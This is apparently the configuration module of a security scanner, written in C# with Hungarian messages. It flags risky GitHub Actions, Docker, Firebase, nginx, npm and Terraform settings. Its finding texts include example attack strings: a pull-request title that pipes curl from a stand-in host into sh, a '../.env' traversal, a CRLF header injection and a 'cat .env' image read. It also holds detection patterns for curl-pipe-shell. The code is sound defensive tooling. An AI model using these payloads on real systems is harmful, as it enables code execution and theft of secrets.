// Beállítások biztonsága: adatbázis-jogok, GitHub Actions, Docker, Vercel, Firebase, nginx, npm és a zárolófájl.
using System;
using System.Collections.Generic;
using System.Text.RegularExpressions;

namespace Mantis.Core
{
    public class ConfigModule : IScanModule
    {
        public string Id { get { return "config"; } } public string Name { get { return "Beállítások és adatbázis"; } }
        const RegexOptions I = RegexOptions.IgnoreCase;
        ScanContext c; int n;
        public string Run(ScanContext ctx)
        {
            c = ctx; n = 0; int sql = DbAudit.Run(c); foreach (SourceFile f in c.Files.All)
            {
                if (!f.Text) continue; string r = f.Rel.ToLowerInvariant(), nm = f.Name.ToLowerInvariant(); bool yml = f.Ext == ".yml" || f.Ext == ".yaml", known = true; if (FileSet.IsTest(f.Rel)) continue; c.Check();
                if (yml && r.Contains(".github/workflows/")) Actions(f); else if (nm.StartsWith("dockerfile") || nm == "containerfile") Docker(f); else if (yml && nm.Contains("compose")) Compose(f); else if (f.Ext == ".rules" || nm == "database.rules.json") Firebase(f); else if (nm == "vercel.json" || nm == "netlify.toml" || nm == "_headers") Headers(f); else if (f.Ext == ".conf" || nm == ".htaccess") Server(f); else if (nm == "config.toml" && r.Contains("supabase/")) SupaConfig(f); else if (nm == ".npmrc") Npmrc(f); else if (nm == "package-lock.json" || nm == "pnpm-lock.yaml" || nm == "yarn.lock") Lock(f); else if (f.Ext == ".tf") Terraform(f); else known = false;
                if (known) { n++; f.Release(); }
            }
            return n + " beállításfájl, " + sql + " SQL-fájl";
        }
        void Add(string id, Severity s, Confidence cf, SourceFile f, int i, string t, string d, string attack, string fix, int cwe) { string[] l = f.Lines(); if (i < l.Length && l[i].Contains("mantis-ignore")) return; int g = t.IndexOf(": ", StringComparison.Ordinal); c.Add(new Finding { RuleId = id, Category = Category.Security, Severity = s, Confidence = cf, File = f.Rel, Line = i + 1, Title = t, Group = g > 0 ? t.Substring(0, g) : t, Detail = d, Attack = attack, Fix = fix, Snippet = i < l.Length ? SecretModule.MaskLine(Util.Trunc(l[i].Trim(), 200)) : "", Reference = "https://cwe.mitre.org/data/definitions/" + cwe + ".html" }); }
        /// <summary>Melyik útvonalra vonatkozik a fejléc (vercel.json, netlify.toml, _headers).</summary>
        static string Route(string[] l, int i) { for (int k = i; k >= 0 && k > i - 40; k--) { Match m = Regex.Match(l[k], @"""source""\s*:\s*""([^""]+)""|^\s*for\s*=\s*""([^""]+)""|^(/\S*)\s*$"); if (m.Success) return " Erre az útvonalra vonatkozik: " + m.Groups[1].Value + m.Groups[2].Value + m.Groups[3].Value; } return ""; }
        static int Indent(string s) { int k = 0; while (k < s.Length && (s[k] == ' ' || s[k] == '-')) k++; return k; }

        void Actions(SourceFile f)
        {
            string all = f.ReadAll(); string[] l = f.Lines(); bool target = Regex.IsMatch(all, @"(?m)^\s*(-\s*)?pull_request_target\b|^on:.*pull_request_target|^\s*workflow_run\s*:"); int run = -1;
            for (int i = 0; i < l.Length; i++)
            {
                string s = l[i]; if (s.TrimStart().StartsWith("#") || s.Trim().Length == 0) continue; int ind = Indent(s); if (run >= 0 && ind <= run) run = -1; bool head = Regex.IsMatch(s, @"^\s*(-\s*)?(run|script)\s*:"); if (head) run = ind;
                if (run >= 0) { Match m = Regex.Match(s, @"\$\{\{[^}]*(github\.event\.(issue|pull_request|comment|review|review_comment|discussion|head_commit|commits|pages|workflow_run)[\w.\[\]*]*\.(title|body|ref|label|message|name|email|head_branch|page_name|default_branch)|github\.head_ref)[^}]*\}\}"); if (m.Success) Add("ci.script-injection", Severity.Critical, Confidence.High, f, i, "Parancs-befecskendezés a GitHub Actionsben: " + m.Groups[1].Value, "A GitHub ezt az értéket a parancs lefutása előtt behelyettesíti a szkriptbe. A címet vagy ágnevet bárki megadhatja, aki hibajegyet vagy pull requestet nyit, így saját parancsa fut a tárolód jogaival.", "Pull request címe: \"; curl gonosz.hu/x | sh #", "Tedd env: változóba (env: CIM: ${{ … }}), és a parancsban \"$CIM\" formában használd.", 78); if (Regex.IsMatch(s, @"\b(echo|printf|cat)\b.*\$\{\{\s*secrets\.", I) && !Regex.IsMatch(s, @">|\|")) Add("ci.secret-echo", Severity.High, Confidence.Medium, f, i, "Titok kiírása a naplóba", "A GitHub kitakarja a pontos értéket, de a kódolt vagy darabolt változatát már nem.", "", "Ne írd ki a titkot.", 532); }
                Match u = Regex.Match(s, @"^\s*(?:-\s*)?uses\s*:\s*['""]?([\w.-]+)/([\w./-]+)@([\w./-]+)"); if (u.Success && !Regex.IsMatch(u.Groups[3].Value, "^[0-9a-f]{40}$") && !Regex.IsMatch(u.Groups[1].Value, "^(actions|github)$")) { bool br = Regex.IsMatch(u.Groups[3].Value, "^(main|master|latest|dev|HEAD)$"); Add("ci.unpinned-action", br ? Severity.Medium : Severity.Low, Confidence.High, f, i, "Rögzítetlen külső action: " + u.Groups[1].Value + "/" + u.Groups[2].Value, "A(z) „" + u.Groups[3].Value + "” címke bármikor másik kódra mutathat. Ha az action szerzőjét feltörik, a módosított kód a titkaiddal együtt fut (így történt a tj-actions esetében 2025-ben).", "", "Rögzítsd a teljes commit-azonosítóra: uses: " + u.Groups[1].Value + "/" + u.Groups[2].Value + "@<40 karakteres sha>", 829); }
                if (target && Regex.IsMatch(s, @"ref\s*:\s*.*(pull_request\.head|head_ref|workflow_run\.head)")) Add("ci.pwn-request", Severity.Critical, Confidence.High, f, i, "Idegen kód futhat a titkaiddal", "A pull_request_target a te titkaiddal és írási jogoddal fut, itt viszont a pull request szerzőjének kódját tölti le. Ha abból bármi lefut (npm install is), a titkok kivihetők.", "Pull request módosított package.json postinstall szkripttel", "Használj sima pull_request eseményt, vagy ne töltsd le a pull request kódját.", 829);
                if (Regex.IsMatch(s, @"^\s*permissions\s*:\s*write-all")) Add("ci.write-all", Severity.Medium, Confidence.High, f, i, "Teljes írási jog a munkafolyamatnak", "Egy feltört lépés a kódot, a kiadásokat és a csomagokat is átírhatja.", "", "Csak a szükséges jogot add meg, például permissions: contents: read.", 250); PipeShell(f, i);
            }
        }
        void PipeShell(SourceFile f, int i) { if (Regex.IsMatch(f.Lines()[i], @"\b(curl|wget)\b[^|;]*\bhttp://[^|;]*\|\s*(sudo\s+)?(ba|z)?sh\b", I)) Add("ci.curl-pipe", Severity.High, Confidence.High, f, i, "Titkosítatlanul letöltött szkript futtatása", "A http:// letöltést útközben kicserélhetik, és a tartalma azonnal lefut.", "", "Https címet használj, és ellenőrizd a letöltött fájl ujjlenyomatát.", 494); }
        void Docker(SourceFile f)
        {
            string[] l = f.Lines(); string dir = f.Dir; for (int i = 0; i < l.Length; i++)
            {
                string s = l[i].Trim(); Match m = Regex.Match(s, @"^(ENV|ARG)\s+(\w*(?:SECRET|PASSWORD|PASSWD|TOKEN|API_?KEY|PRIVATE_KEY)\w*)[=\s]+['""]?([^\s'""$]{6,})", I); if (m.Success) Add("docker.secret", Severity.High, Confidence.High, f, i, "Titok a Docker-képben: " + m.Groups[2].Value, "Az ENV és ARG értékei a kép rétegeiben maradnak: aki letölti a képet, a docker history paranccsal kiolvassa.", "docker history --no-trunc <kép>", "Futáskor add át (--env-file), buildhez a RUN --mount=type=secret formát használd.", 522);
                if (Regex.IsMatch(s, @"^(COPY|ADD)\s+(--\S+\s+)*\.\s+", I)) { SourceFile ig = c.Files.Get(FileSet.Join(dir, ".dockerignore")); SourceFile env = c.Files.All.Find(delegate (SourceFile x) { return x.Dir == dir && x.Name.StartsWith(".env") && !Regex.IsMatch(x.Name, "example|sample|template", I); }); if (env != null && (ig == null || !Regex.IsMatch(ig.ReadAll(), @"(?m)^\s*(\*\*/)?\.env"))) Add("docker.env-copied", Severity.High, Confidence.High, f, i, "A .env bekerül a Docker-képbe: " + env.Rel, "Ez a sor mindent bemásol, és a .dockerignore " + (ig == null ? "hiányzik" : "nem zárja ki a .env fájlt") + ". Aki letölti a képet, megkapja a titkaidat.", "docker run --rm <kép> cat .env", "Írd be a .dockerignore fájlba: .env*", 538); } PipeShell(f, i);
            }
        }
        void Compose(SourceFile f)
        {
            string[] l = f.Lines(); for (int i = 0; i < l.Length; i++)
            {
                string s = l[i].Trim(); if (s.StartsWith("#")) continue; if (Regex.IsMatch(s, @"^privileged\s*:\s*true", I)) Add("docker.privileged", Severity.High, Confidence.High, f, i, "Teljes gazdagép-jogú tároló", "A privileged tárolóból a gazdagép egésze átvehető.", "", "Vedd ki, és csak a szükséges cap_add jogot add meg.", 250); if (s.Contains("/var/run/docker.sock")) Add("docker.sock", Severity.High, Confidence.High, f, i, "A tároló vezérelheti a Dockert", "A docker.sock elérése a gazdagép rendszergazdai jogával egyenértékű.", "", "Ne csatold be, vagy tegyél elé szűrő proxyt.", 250);
                Match p = Regex.Match(s, @"^-\s*['""]?(\d+):(5432|3306|27017|6379|9200|5984|11211|1433)\b"); if (p.Success) Add("docker.db-port", Severity.Medium, Confidence.High, f, i, "Az adatbázis portja a hálózatra nyílik: " + p.Groups[2].Value, "Cím megadása nélkül a Docker minden hálózati kártyán megnyitja a portot, és a gép tűzfalát is megkerüli.", "", "Írd elé: 127.0.0.1:" + p.Groups[1].Value + ":" + p.Groups[2].Value + ", vagy töröld, ha csak a többi tároló használja.", 668);
                Match w = Regex.Match(s, @"(\w*(?:PASSWORD|SECRET)\w*)\s*[:=]\s*['""]?(postgres|root|admin|password|secret|changeme|example|test|123456?|mysql)['""]?\s*$", I); if (w.Success) Add("docker.weak-password", Severity.Medium, Confidence.High, f, i, "Alapértelmezett jelszó: " + w.Groups[1].Value, "Ez az első jelszavak egyike, amit a robotok kipróbálnak.", "", "Erős jelszót adj meg a .env fájlból: ${" + w.Groups[1].Value + "}", 521);
            }
        }
        void Firebase(SourceFile f)
        {
            string[] l = f.Lines(); string path = ""; for (int i = 0; i < l.Length; i++)
            {
                string s = l[i]; Match p = Regex.Match(s, @"match\s+(/\S+)"); if (p.Success) path = p.Groups[1].Value; Match m = Regex.Match(s, @"allow\s+([\w,\s]+?)\s*(?::\s*if\s+(.*?))?\s*;"); bool json = f.Ext == ".json"; Match j = Regex.Match(s, @"""\.(read|write)""\s*:\s*(""?true""?)");
                if (json && j.Success) Add("db.firebase-open", j.Groups[1].Value == "write" ? Severity.Critical : Severity.High, Confidence.High, f, i, "Nyitott Firebase-szabály", "Bejelentkezés nélkül bárki " + (j.Groups[1].Value == "write" ? "átírhatja" : "kiolvashatja") + " ezt a részt.", "GET https://<projekt>.firebaseio.com/.json", "Kösd a feltételt az auth.uid értékéhez.", 862);
                if (json || !m.Success) continue; bool write = Regex.IsMatch(m.Groups[1].Value, "write|create|update|delete"); string w = m.Groups[2].Value.Trim();
                if (w.Length == 0 || w == "true") Add("db.firebase-open", write ? Severity.Critical : path.Contains("**") ? Severity.High : Severity.Low, Confidence.High, f, i, "Nyitott Firebase-szabály: " + path, "Bejelentkezés nélkül bárki " + (write ? "módosíthatja" : "kiolvashatja") + " ezeket az adatokat.", "", "allow " + m.Groups[1].Value.Trim() + ": if request.auth.uid == resource.data.userId;", 862); else if (write && Regex.IsMatch(w, @"^request\.auth\s*(\.uid\s*)?!=\s*null$")) Add("db.firebase-open", Severity.High, Confidence.High, f, i, "Bármely felhasználó írhatja: " + path, "A szabály csak a bejelentkezést nézi, azt nem, hogy kié az adat.", "", "Hasonlítsd össze a request.auth.uid értéket a tulajdonossal.", 863); else if (Regex.IsMatch(w, @"request\.time\s*<\s*timestamp\.date")) Add("db.firebase-open", Severity.High, Confidence.High, f, i, "Tesztmódú Firebase-szabály: " + path, "A megadott dátumig bárki hozzáfér minden adathoz.", "", "Írj végleges szabályokat.", 862);
            }
        }
        void Headers(SourceFile f)
        {
            string all = f.ReadAll(); string[] l = f.Lines(); for (int i = 0; i < l.Length; i++) { string s = l[i]; if (Regex.IsMatch(s, @"(^|[;""\s])sandbox\b(?![^;""]*allow-same-origin)", I)) continue; /* elszigetelt oldal: a szkript nem fér a webhely adataihoz */ if (Regex.IsMatch(s, @"script-src[^;""]*'unsafe-inline'", I) && !Regex.IsMatch(s, @"script-src[^;""]*('nonce-|'strict-dynamic'|'sha256-)", I)) Add("web.csp-weak", Severity.Low, Confidence.High, f, i, "A CSP engedi a beágyazott szkriptet", "Az unsafe-inline miatt a tartalomvédelmi szabály egy befecskendezett szkriptet nem állít meg." + Route(l, i), "", "Vedd ki a script-src részből, és használj nonce vagy sha256 értéket.", 1021); }
            if (Regex.IsMatch(all, @"Access-Control-Allow-Credentials""?[^}]{0,40}true", I)) for (int i = 0; i < l.Length; i++) if (Regex.IsMatch(l[i], "Access-Control-Allow-Origin", I) && Regex.IsMatch(l[i] + (i + 1 < l.Length ? l[i + 1] : ""), @"""\*""|:\s*\*")) Add("web.cors-any", Severity.Medium, Confidence.High, f, i, "Minden oldalnak nyitott CORS", "A „*” és a sütik engedélyezése együtt hibás beállítás: szándék szerint bármely oldal elérné a bejelentkezett adatokat.", "", "Sorold fel a saját címeidet.", 942);
        }
        void Server(SourceFile f)
        {
            string[] l = f.Lines(); string loc = null; for (int i = 0; i < l.Length; i++)
            {
                string s = l[i].Trim(); if (s.StartsWith("#")) continue; Match m = Regex.Match(s, @"^location\s+(?:\^~\s+)?(/[^\s{]*)\s*\{"); if (m.Success) loc = m.Groups[1].Value; else if (s.StartsWith("}")) loc = null; Match a = Regex.Match(s, @"alias\s+(\S+/)\s*;"); if (a.Success && loc != null && !loc.EndsWith("/")) Add("web.nginx-alias", Severity.High, Confidence.High, f, i, "Kitörés a mappából egy hiányzó perjel miatt: " + loc, "A location végén nincs perjel, az alias végén van. Emiatt a „" + loc + "../” cím a megadott mappa szülőjébe lép, és onnan bármely fájl letölthető.", "GET " + loc + "../.env", "Írd így: location " + loc + "/ { … }", 22);
                if (Regex.IsMatch(s, @"^autoindex\s+on|^Options\b.*(?<!-)\bIndexes\b", I)) Add("web.dir-listing", Severity.Medium, Confidence.High, f, i, "Bekapcsolt mappalistázás", "Ha nincs kezdőlap, a látogató a mappa összes fájlját látja.", "", "autoindex off; illetve Options -Indexes", 548); if (Regex.IsMatch(s, @"return\s+30[12]\s+.*\$(uri|document_uri)\b|proxy_pass\s+.*\$uri\b")) Add("web.nginx-crlf", Severity.Medium, Confidence.High, f, i, "Fejléc-befecskendezés az nginx beállításban", "A $uri dekódolt érték, így a %0d%0a új sort, vele új fejlécet visz a válaszba.", "GET /%0d%0aSet-Cookie:%20x=1", "Használd a $request_uri változót.", 113);
            }
        }
        void SupaConfig(SourceFile f)
        {
            string[] l = f.Lines(); string fn = null; for (int i = 0; i < l.Length; i++)
            {
                Match m = Regex.Match(l[i], @"^\s*\[functions\.""?([\w-]+)""?\]"); if (m.Success) fn = m.Groups[1].Value; else if (Regex.IsMatch(l[i], @"^\s*\[")) fn = null; if (fn == null || !Regex.IsMatch(l[i], @"^\s*verify_jwt\s*=\s*false")) continue; string code = ""; foreach (SourceFile x in c.Files.All) if (x.Text && x.Rel.Contains("functions/" + fn + "/")) { code += x.ReadAll(); x.Release(); }
                bool own = Regex.IsMatch(code, @"getUser|getClaims|Authorization|signature|verify|webhook|secret", I); Add("db.function-open", own ? Severity.Info : Severity.High, own ? Confidence.Low : Confidence.High, f, i, "Bejelentkezés nélkül hívható függvény: " + fn, own ? "A beépített ellenőrzés ki van kapcsolva, de a kód maga is ellenőriz. Nézd meg, hogy minden ágban." : "A beépített ellenőrzés ki van kapcsolva, és a függvény kódjában sincs másik. Bárki hívhatja.", "POST /functions/v1/" + fn, "Töröld a verify_jwt = false sort, vagy ellenőrizd a hívót a kódban (auth.getUser).", 306);
            }
        }
        void Npmrc(SourceFile f) { string[] l = f.Lines(); for (int i = 0; i < l.Length; i++) { if (Regex.IsMatch(l[i], @"_(authToken|password|auth)\s*=\s*[^\s$]{8,}")) Add("leak.npm-token", Severity.Critical, Confidence.High, f, i, "Csomagkezelő-token a projektben", "Ezzel a tokennel a nevedben lehet csomagot kiadni vagy privát csomagot letölteni.", "", "Vond vissza az npm oldalán, és írd ezt: _authToken=${NPM_TOKEN}", 522); if (Regex.IsMatch(l[i], @"strict-ssl\s*=\s*false|registry\s*=\s*http://", I)) Add("dep.insecure-registry", Severity.High, Confidence.High, f, i, "Csomagok letöltése ellenőrzés nélkül", "Útközben kicserélt csomag települhet.", "", "Használj https:// tárolót, és töröld a strict-ssl=false sort.", 494); } }
        void Lock(SourceFile f)
        {
            string[] l = f.Lines(); int odd = 0, scripts = 0, first = -1; string name = "", names = ""; for (int i = 0; i < l.Length; i++)
            {
                Match k = Regex.Match(l[i], @"^\s*""(?:.*node_modules/)?([^""]+)"":\s*\{"); if (k.Success) name = k.Groups[1].Value; Match m = Regex.Match(l[i], @"(?:""resolved"":\s*""|^\s+resolved\s+""|tarball:\s*)((?:git\+)?(?:https?|ssh|git)://([^/""\s]+)[^""\s,}]*)"); if (m.Success && odd < 10) { string h = m.Groups[2].Value.ToLowerInvariant(); int at = h.IndexOf('@'); if (at >= 0) h = h.Substring(at + 1); bool plain = m.Groups[1].Value.StartsWith("http://"); if (plain || !Regex.IsMatch(h, @"^(registry\.npmjs\.org|registry\.yarnpkg\.com|npm\.pkg\.github\.com|codeload\.github\.com|github\.com|npm\.jsr\.io)$")) { odd++; Add("dep.odd-source", plain ? Severity.High : Severity.Medium, Confidence.High, f, i, "Csomag szokatlan forrásból: " + h, "A zárolófájl szerint ez a csomag nem a hivatalos tárolóból települ" + (plain ? ", ráadásul titkosítatlanul" : "") + ". Egy módosított zárolófájl így észrevétlenül idegen kódot hozhat be.", "", "Ha nem te állítottad be, töröld a bejegyzést, és telepítsd újra a hivatalos tárolóból.", 494); } }
                if (l[i].IndexOf("\"hasInstallScript\": true", StringComparison.Ordinal) >= 0 || Regex.IsMatch(l[i], @"^\s+requiresBuild:\s*true")) { scripts++; if (first < 0) first = i; if (scripts <= 8) names += (names.Length > 0 ? ", " : "") + name; }
            }
            if (scripts > 0) Add("dep.install-scripts", Severity.Info, Confidence.High, f, first, scripts + " csomag telepítéskor programot futtat", "Ezek a csomagok az npm install alatt a te jogaiddal futtatnak kódot: " + names + (scripts > 8 ? "…" : "") + ". A legtöbbnél ez rendes működés, de a kártevő csomagok is így indulnak.", "", "Ellenőrizd a neveket. Gyanú esetén: npm install --ignore-scripts.", 506);
        }
        void Terraform(SourceFile f) { string[] l = f.Lines(); bool ing = false; for (int i = 0; i < l.Length; i++) { if (Regex.IsMatch(l[i], @"\bingress\b|type\s*=\s*""ingress""")) ing = true; else if (Regex.IsMatch(l[i], @"\begress\b")) ing = false; if (ing && l[i].Contains("0.0.0.0/0")) { string near = string.Join("\n", l, Math.Max(0, i - 8), Math.Min(l.Length - Math.Max(0, i - 8), 12)); Match p = Regex.Match(near, @"from_port\s*=\s*(22|3389|5432|3306|27017|6379|0)\b"); if (p.Success) Add("cloud.open-port", Severity.High, Confidence.High, f, i, "Az egész internetnek nyitott port: " + p.Groups[1].Value, "Ezt a szolgáltatást bárki elérheti és próbálgathatja.", "", "Csak a saját címtartományodat engedd be.", 284); } if (Regex.IsMatch(l[i], @"acl\s*=\s*""public-read")) Add("cloud.public-bucket", Severity.High, Confidence.High, f, i, "Nyilvános tárhely", "A tárhely minden fájlja letölthető.", "", "acl = \"private\"", 732); } }
    }
}
